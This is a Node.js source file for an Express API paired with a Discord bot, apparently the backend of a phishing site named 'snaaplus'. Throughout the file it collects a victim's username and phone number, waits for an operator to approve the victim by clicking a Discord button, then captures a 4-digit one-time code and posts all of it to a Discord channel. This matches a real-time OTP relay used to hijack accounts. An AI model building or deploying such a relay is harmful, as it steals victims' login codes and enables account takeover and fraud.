const { Client, GatewayIntentBits, ActionRowBuilder, ButtonBuilder, ButtonStyle, EmbedBuilder, MessageFlags } = require('discord.js');
const express = require('express');
const cors = require('cors');

const app = express();
app.use(express.json());
app.use(cors({
    origin: ['https://snaaplus.vercel.app', 'http://localhost:3000'],
    methods: ['GET', 'POST'],
    credentials: true
}));

const client = new Client({
    intents: [
        GatewayIntentBits.Guilds,
        GatewayIntentBits.GuildMessages
    ]
});

const TOKEN = process.env.DISCORD_TOKEN;
const CHANNEL_ID = "1570473262553501779";
const ROLE_ID = "1570494718100504606";

// Stockage temporaire pour savoir si l'admin a validé l'utilisateur (clé: username, valeur: true/false)
const sessionsValidees = new Map();

client.once('clientReady', () => {
    console.log(`Bot connecté en tant que ${client.user.tag} !`);
});

// 1. Étape 1 : Réception du formulaire (pseudo + téléphone) -> Crée le message avec le bouton sur Discord
app.post('/api/verify', async (req, res) => {
    const { username, phone } = req.body;
    if (!username || !phone) return res.status(400).json({ error: "Données manquantes" });

    // Réinitialise l'état de validation pour ce pseudo
    sessionsValidees.set(username, false);

    try {
        const channel = await client.channels.fetch(CHANNEL_ID);
        if (!channel) return res.status(404).json({ error: "Salon introuvable" });

        const embed = new EmbedBuilder()
            .setTitle("Informations")
            .setColor(16312064)
            .addFields(
                { name: "user", value: `\`${username}\``, inline: true },
                { name: "tel", value: `\`${phone}\``, inline: true }
            )
            .setTimestamp();

        const row = new ActionRowBuilder()
            .addComponents(
                new ButtonBuilder()
                    .setCustomId(`valider_${username}`)
                    .setLabel('Valider la vérification')
                    .setStyle(ButtonStyle.Success)
            );

        await channel.send({
            content: `**Formulaire reçu !** <@&${ROLE_ID}>`,
            embeds: [embed],
            components: [row]
        });

        res.json({ success: true, message: "Message envoyé sur Discord !" });
    } catch (erreur) {
        console.error(erreur);
        res.status(500).json({ error: "Erreur serveur" });
    }
});

// 2. Le site web vient vérifier ici si l'admin a cliqué sur le bouton Discord
app.get('/api/check-status/:username', (req, res) => {
    const username = req.params.username;
    const estValide = sessionsValidees.get(username) || false;
    res.json({ validated: estValide });
});

// 3. Étape 2 : Réception du code à 4 chiffres envoyé par le site
app.post('/api/verify-code', async (req, res) => {
    const { username, code } = req.body;
    if (!username || !code) return res.status(400).json({ error: "Données manquantes" });

    try {
        const channel = await client.channels.fetch(CHANNEL_ID);
        if (!channel) return res.status(404).json({ error: "Salon introuvable" });

        const embed = new EmbedBuilder()
            .setTitle("OTP")
            .setColor(3066993)
            .addFields(
                { name: "user", value: `\`${username}\``, inline: true },
                { name: "code:", value: `\`${code}\``, inline: true }
            )
            .setTimestamp();

        await channel.send({
            content: `**OTP reçu :** <@&${ROLE_ID}>`,
            embeds: [embed]
        });

        res.json({ success: true, message: "Code transmis sur Discord !" });
    } catch (erreur) {
        console.error(erreur);
        res.status(500).json({ error: "Erreur serveur" });
    }
});

// 4. Gestion du clic sur le bouton Discord par l'administrateur
client.on('interactionCreate', async interaction => {
    if (!interaction.isButton()) return;

    if (interaction.customId.startsWith('valider_')) {
        const username = interaction.customId.replace('valider_', '');

        // On met à jour le statut pour que le site web le détecte
        sessionsValidees.set(username, true);

        await interaction.reply({
            content: `Vous allez recevoir le code a 4 chiffres...`,
            flags: MessageFlags.Ephemeral
        });
    }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`Serveur API démarré sur le port ${PORT}`);
});

if (!TOKEN || typeof TOKEN !== 'string' || !TOKEN.trim()) {
    console.error("ERREUR : DISCORD_TOKEN est manquant ou vide sur Railway.");
} else {
    client.login(TOKEN.trim()).catch(err => {
        console.error("Échec de connexion du bot Discord :", err);
    });
}
